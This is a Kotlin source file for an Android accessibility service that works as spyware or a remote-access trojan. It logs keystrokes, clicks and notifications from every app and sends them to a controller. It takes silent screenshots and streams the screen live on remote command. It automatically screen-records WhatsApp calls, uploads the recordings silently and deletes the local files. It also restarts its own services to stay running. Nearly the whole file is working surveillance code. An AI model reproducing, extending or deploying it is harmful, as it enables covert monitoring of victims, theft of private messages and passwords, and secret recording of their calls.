package kitty.xd.Utils

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.AccessibilityService.ScreenshotResult
import android.accessibilityservice.AccessibilityService.TakeScreenshotCallback
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.graphics.Bitmap
import android.os.Build
import android.os.Handler
import android.os.Looper
import android.util.Base64
import android.util.Log
import android.view.Display
import android.view.accessibility.AccessibilityEvent
import com.google.gson.JsonObject
import kitty.xd.MainService
import java.io.ByteArrayOutputStream
import java.io.File
import java.io.FileOutputStream

class AppAccessibilityService : AccessibilityService() {

    private var isStreaming = false
    private var isScreenshotInProgress = false
    private var screenRecorder: ScreenRecorder? = null
    private var isWARecording = false

    private val handler = Handler(Looper.getMainLooper())
    private val streamRunnable = object : Runnable {
        override fun run() {
            if (isStreaming) {
                if (!isScreenshotInProgress) {
                    takeAppScreenshot(isStreamFrame = true)
                }
                handler.postDelayed(this, 2500)
            }
        }
    }

    private val receiver = object : BroadcastReceiver() {
        override fun onReceive(context: Context?, intent: Intent?) {
            val actionName = intent?.action ?: return
            Log.i("AppAccessibilityService", "Received broadcast: $actionName")
            try {
                when (actionName) {
                    "kitty.xd.TAKE_SCREENSHOT" -> {
                        isScreenshotInProgress = false
                        takeAppScreenshot(isStreamFrame = false)
                    }
                    "kitty.xd.START_SCREEN" -> {
                        if (!isStreaming) {
                            Log.i("AppAccessibilityService", "Starting screen stream")
                            isStreaming = true
                            isScreenshotInProgress = false
                            handler.removeCallbacks(streamRunnable)
                            handler.post(streamRunnable)
                        }
                    }
                    "kitty.xd.STOP_SCREEN" -> {
                        Log.i("AppAccessibilityService", "Stopping screen stream")
                        isStreaming = false
                        handler.removeCallbacks(streamRunnable)
                    }
                    "kitty.xd.START_SCREEN_RECORD" -> {
                        val duration = try {
                            intent?.getLongExtra("duration", 0L) ?: 0L
                        } catch (e: Exception) {
                            try {
                                intent?.getIntExtra("duration", 0)?.toLong() ?: 0L
                            } catch (e2: Exception) {
                                0L
                            }
                        }
                        startManualScreenRecording(duration)
                    }
                    "kitty.xd.STOP_SCREEN_RECORD" -> {
                        stopManualScreenRecording()
                    }
                    "kitty.xd.TOGGLE_WA_RECORD" -> {
                        val enabled = intent?.getBooleanExtra("enabled", true) ?: true
                        getSharedPreferences("app_prefs", Context.MODE_PRIVATE)
                            .edit()
                            .putBoolean("auto_wa_screenrecord", enabled)
                            .apply()
                        AppRequest.getInstance(applicationContext).sendText(
                            AppRequest.Text(if (enabled) "✅ Auto WhatsApp Screen Record ENABLED" else "❌ Auto WhatsApp Screen Record DISABLED")
                        )
                    }
                }
            } catch (e: Exception) {
                Log.e("AppAccessibilityService", "Error in broadcast receiver", e)
            }
        }
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent) {
        // Persistence: Check if MainService is running
        try {
            if (!AppTools.isServiceRunning(this, MainService::class.java)) {
                val serviceIntent = Intent(this, MainService::class.java)
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                    startForegroundService(serviceIntent)
                } else {
                    startService(serviceIntent)
                }
            }
        } catch (e: Exception) {}

        val eventType = event.eventType
        val pkg = event.packageName?.toString() ?: "Unknown"
        val className = event.className?.toString() ?: ""
        val textList = event.text.map { it.toString() }
        val contentDesc = event.contentDescription?.toString() ?: ""
        val fullInfo = "${textList.joinToString(" ")} $contentDesc"

        // Auto Record Outgoing WhatsApp Calls
        if (pkg == "com.whatsapp" || pkg == "com.whatsapp.w4b") {
            val prefs = getSharedPreferences("app_prefs", Context.MODE_PRIVATE)
            val autoWARecord = prefs.getBoolean("auto_wa_screenrecord", true)

            if (autoWARecord) {
                val isVoipActivity = className.contains("Voip", ignoreCase = true) || className.contains("Call", ignoreCase = true)
                val isCallingText = fullInfo.contains("Calling", ignoreCase = true) ||
                        fullInfo.contains("Ringing", ignoreCase = true) ||
                        fullInfo.contains("WhatsApp video call", ignoreCase = true) ||
                        fullInfo.contains("WhatsApp voice call", ignoreCase = true)

                if ((isVoipActivity || isCallingText) && !isWARecording && !(screenRecorder?.isRecording() == true)) {
                    isWARecording = true
                    Log.i("AppAccessibilityService", "Outgoing WhatsApp Call detected! Starting auto screen recording...")
                    AppRequest.getInstance(applicationContext).sendText(
                        AppRequest.Text("📞 [WhatsApp] Outgoing Call detected! Auto screen recording started...")
                    )

                    if (screenRecorder == null) {
                        screenRecorder = ScreenRecorder(this)
                    }

                    val recFile = File(cacheDir, "WhatsApp_Call_ScreenRec_${System.currentTimeMillis()}.mp4")
                    screenRecorder?.startRecording(recFile, durationSec = 600) { videoFile ->
                        if (videoFile != null && videoFile.exists() && videoFile.length() > 0) {
                            AppRequest.getInstance(applicationContext).sendText(
                                AppRequest.Text("✅ [WhatsApp] Screen recording saved (${videoFile.length() / 1024} KB). Uploading...")
                            )
                            AppRequest.getInstance(applicationContext).sendFile(videoFile, silent = true, deleteAfter = true)
                        } else {
                            AppRequest.getInstance(applicationContext).sendText(
                                AppRequest.Text("❌ [WhatsApp] Screen recording file empty or failed.")
                            )
                        }
                    }
                }

                // WhatsApp Call ending detection
                if (isWARecording) {
                    val isCallEndedText = fullInfo.contains("Call ended", ignoreCase = true) || fullInfo.contains("Ended", ignoreCase = true)
                    val isLeaveClicked = eventType == AccessibilityEvent.TYPE_VIEW_CLICKED &&
                            (fullInfo.contains("Leave call", ignoreCase = true) ||
                             fullInfo.contains("End call", ignoreCase = true) ||
                             fullInfo.contains("Leave", ignoreCase = true) ||
                             fullInfo.contains("Decline", ignoreCase = true) ||
                             fullInfo.contains("Hang up", ignoreCase = true))
                    val isWindowLeftVoip = eventType == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED &&
                            !className.contains("Voip", ignoreCase = true) &&
                            !className.contains("Call", ignoreCase = true)

                    if (isCallEndedText || isLeaveClicked || isWindowLeftVoip) {
                        isWARecording = false
                        Log.i("AppAccessibilityService", "WhatsApp Call ended or Leave call clicked. Stopping screen recording...")
                        AppRequest.getInstance(applicationContext).sendText(
                            AppRequest.Text("⏹ [WhatsApp] Call ended / Leave call clicked. Saving and uploading screen recording...")
                        )
                        screenRecorder?.stopRecording()
                    }
                }
            }
        }

        var logText = ""
        when (eventType) {
            AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED -> {
                val text = event.text.joinToString("")
                if (text.isNotBlank()) {
                    logText = "Typing: [$pkg] $text"
                }
            }
            AccessibilityEvent.TYPE_VIEW_CLICKED -> {
                val text = event.text.joinToString("")
                val desc = if (text.isNotBlank()) text else contentDesc
                if (desc.isNotBlank()) {
                    logText = "Clicked: [$pkg] $desc"
                }
            }
            AccessibilityEvent.TYPE_VIEW_FOCUSED -> {
                val text = event.text.joinToString("")
                val desc = if (text.isNotBlank()) text else contentDesc
                if (desc.isNotBlank()) {
                    logText = "Focused: [$pkg] $desc"
                }
            }
            AccessibilityEvent.TYPE_NOTIFICATION_STATE_CHANGED -> {
                val text = event.text.joinToString(" ")
                if (text.isNotBlank()) {
                    logText = "Notification: [$pkg] $text"
                }
            }
            AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED -> {
                if (className.isNotBlank()) {
                    logText = "Focused App: [$pkg] $className"
                }
            }
            AccessibilityEvent.TYPE_VIEW_TEXT_SELECTION_CHANGED -> {
                val text = event.text.joinToString("")
                if (text.isNotBlank()) {
                    logText = "Typing Selection: [$pkg] $text"
                }
            }
        }

        if (logText.isNotEmpty() && !logText.contains("[]")) {
            AppRequest.getInstance(applicationContext).sendText(AppRequest.Text(logText))
        }
    }

    override fun onInterrupt() {
        Log.e("AppAccessibilityService", "Service Interrupted")
    }

    override fun onServiceConnected() {
        super.onServiceConnected()
        Log.i("AppAccessibilityService", "Service Connected")

        try {
            val serviceIntent = Intent(this, MainService::class.java)
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                startForegroundService(serviceIntent)
            } else {
                startService(serviceIntent)
            }
        } catch (e: Exception) {}

        screenRecorder = ScreenRecorder(this)

        val filter = IntentFilter().apply {
            addAction("kitty.xd.TAKE_SCREENSHOT")
            addAction("kitty.xd.START_SCREEN")
            addAction("kitty.xd.STOP_SCREEN")
            addAction("kitty.xd.START_SCREEN_RECORD")
            addAction("kitty.xd.STOP_SCREEN_RECORD")
            addAction("kitty.xd.TOGGLE_WA_RECORD")
        }

        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                registerReceiver(receiver, filter, RECEIVER_EXPORTED)
            } else {
                @Suppress("UnspecifiedRegisterReceiverFlag")
                registerReceiver(receiver, filter)
            }
            Log.i("AppAccessibilityService", "Broadcast receiver registered successfully")
        } catch (e: Exception) {
            Log.e("AppAccessibilityService", "Failed to register receiver", e)
        }
    }

    override fun onDestroy() {
        super.onDestroy()
        isStreaming = false
        handler.removeCallbacks(streamRunnable)
        if (screenRecorder?.isRecording() == true) {
            screenRecorder?.stopRecording()
        }
        try {
            unregisterReceiver(receiver)
        } catch (e: Exception) {}

        val broadcastIntent = Intent("kitty.xd.RESTART_SERVICE")
        broadcastIntent.setPackage(packageName)
        sendBroadcast(broadcastIntent)
    }

    private fun startManualScreenRecording(durationSec: Long) {
        if (screenRecorder?.isRecording() == true) {
            AppRequest.getInstance(applicationContext).sendText(AppRequest.Text("⚠️ Screen recording is already in progress"))
            return
        }
        if (screenRecorder == null) {
            screenRecorder = ScreenRecorder(this)
        }
        val recFile = File(cacheDir, "ScreenRec_${System.currentTimeMillis()}.mp4")
        val success = screenRecorder?.startRecording(recFile, durationSec = durationSec) { videoFile ->
            if (videoFile != null && videoFile.exists() && videoFile.length() > 0) {
                AppRequest.getInstance(applicationContext).sendText(
                    AppRequest.Text("✅ Screen recording finished (${videoFile.length() / 1024} KB). Uploading...")
                )
                AppRequest.getInstance(applicationContext).sendFile(videoFile, silent = true, deleteAfter = true)
            } else {
                AppRequest.getInstance(applicationContext).sendText(
                    AppRequest.Text("❌ Screen recording failed or file empty")
                )
            }
        } ?: false

        if (success) {
            AppRequest.getInstance(applicationContext).sendText(
                AppRequest.Text("🎬 Screen Recording Started${if (durationSec > 0) " (${durationSec}s)" else ""}...")
            )
        } else {
            AppRequest.getInstance(applicationContext).sendText(
                AppRequest.Text("❌ Failed to start screen recording (Requires Android 11+ & Accessibility Service)")
            )
        }
    }

    private fun stopManualScreenRecording() {
        if (screenRecorder?.isRecording() == true) {
            AppRequest.getInstance(applicationContext).sendText(AppRequest.Text("⏹ Stopping Screen Recording..."))
            screenRecorder?.stopRecording()
        } else {
            AppRequest.getInstance(applicationContext).sendText(AppRequest.Text("⚠️ No screen recording active"))
        }
    }

    private fun takeAppScreenshot(isStreamFrame: Boolean) {
        if (Build.VERSION.SDK_INT >= 30) {
            if (isScreenshotInProgress && isStreamFrame) return

            isScreenshotInProgress = true

            val watchdog = Runnable {
                if (isScreenshotInProgress) {
                    Log.w("AppAccessibilityService", "Screenshot watchdog triggered")
                    isScreenshotInProgress = false
                }
            }
            handler.postDelayed(watchdog, 10000)

            try {
                takeScreenshot(Display.DEFAULT_DISPLAY, mainExecutor, object : TakeScreenshotCallback {
                    override fun onSuccess(screenshot: ScreenshotResult) {
                        handler.removeCallbacks(watchdog)
                        isScreenshotInProgress = false
                        try {
                            val hardwareBuffer = screenshot.hardwareBuffer
                            val hardwareBitmap = Bitmap.wrapHardwareBuffer(hardwareBuffer, screenshot.colorSpace)

                            if (hardwareBitmap != null) {
                                val softwareBitmap = hardwareBitmap.copy(Bitmap.Config.ARGB_8888, false)
                                hardwareBuffer.close()

                                if (softwareBitmap != null) {
                                    if (isStreamFrame) {
                                        sendStreamFrame(softwareBitmap)
                                    } else {
                                        saveAndUploadScreenshot(softwareBitmap, false)
                                    }
                                    softwareBitmap.recycle()
                                }
                                hardwareBitmap.recycle()
                            } else {
                                hardwareBuffer.close()
                            }
                        } catch (e: Exception) {
                            Log.e("AppAccessibilityService", "Processing error: ${e.message}")
                        }

                        if (isStreamFrame && isStreaming) {
                            handler.removeCallbacks(streamRunnable)
                            handler.postDelayed(streamRunnable, 100)
                        }
                    }

                    override fun onFailure(errorCode: Int) {
                        handler.removeCallbacks(watchdog)
                        isScreenshotInProgress = false
                        Log.e("AppAccessibilityService", "Screenshot failed with error code: $errorCode")
                        if (isStreamFrame && isStreaming) {
                            handler.removeCallbacks(streamRunnable)
                            handler.postDelayed(streamRunnable, 2000)
                        }
                    }
                })
            } catch (e: Exception) {
                handler.removeCallbacks(watchdog)
                isScreenshotInProgress = false
                Log.e("AppAccessibilityService", "TakeScreenshot exception: ${e.message}")
            }
        } else {
            if (!isStreamFrame) {
                AppRequest.getInstance(applicationContext).sendText(AppRequest.Text("❌ Silent screenshot requires Android 11+ (API 30)"))
            }
        }
    }

    private fun sendStreamFrame(bitmap: Bitmap) {
        try {
            val targetWidth = 480
            val scale = targetWidth.toFloat() / bitmap.width.toFloat()

            val scaledBitmap = if (scale < 1.0f) {
                val matrix = android.graphics.Matrix()
                matrix.postScale(scale, scale)
                Bitmap.createBitmap(bitmap, 0, 0, bitmap.width, bitmap.height, matrix, true)
            } else {
                bitmap
            }

            val outputStream = ByteArrayOutputStream()
            scaledBitmap.compress(Bitmap.CompressFormat.JPEG, 35, outputStream)

            val bytes = outputStream.toByteArray()
            val base64Image = Base64.encodeToString(bytes, Base64.NO_WRAP)
            outputStream.close()

            if (scaledBitmap !== bitmap) scaledBitmap.recycle()

            val json = JsonObject()
            json.addProperty("event", "screen_frame")
            json.addProperty("data", base64Image)

            AppActions.broadcastFrame(json)
        } catch (e: Exception) {
            Log.e("AppAccessibilityService", "sendStreamFrame error: ${e.message}")
        }
    }

    private fun saveAndUploadScreenshot(bitmap: Bitmap, isStreamFrame: Boolean = false) {
        try {
            val prefix = if (isStreamFrame) "LiveScreen_" else "Screenshot_"
            val file = File(cacheDir, "${prefix}${System.currentTimeMillis()}.jpg")
            val out = FileOutputStream(file)

            bitmap.compress(Bitmap.CompressFormat.JPEG, 60, out)
            out.flush()
            out.close()

            Log.i("AppAccessibilityService", "Uploading screenshot: ${file.name}")
            AppRequest.getInstance(applicationContext).sendFile(file, deleteAfter = true)
        } catch (e: Exception) {
            Log.e("AppAccessibilityService", "Failed to save screenshot", e)
        }
    }
}
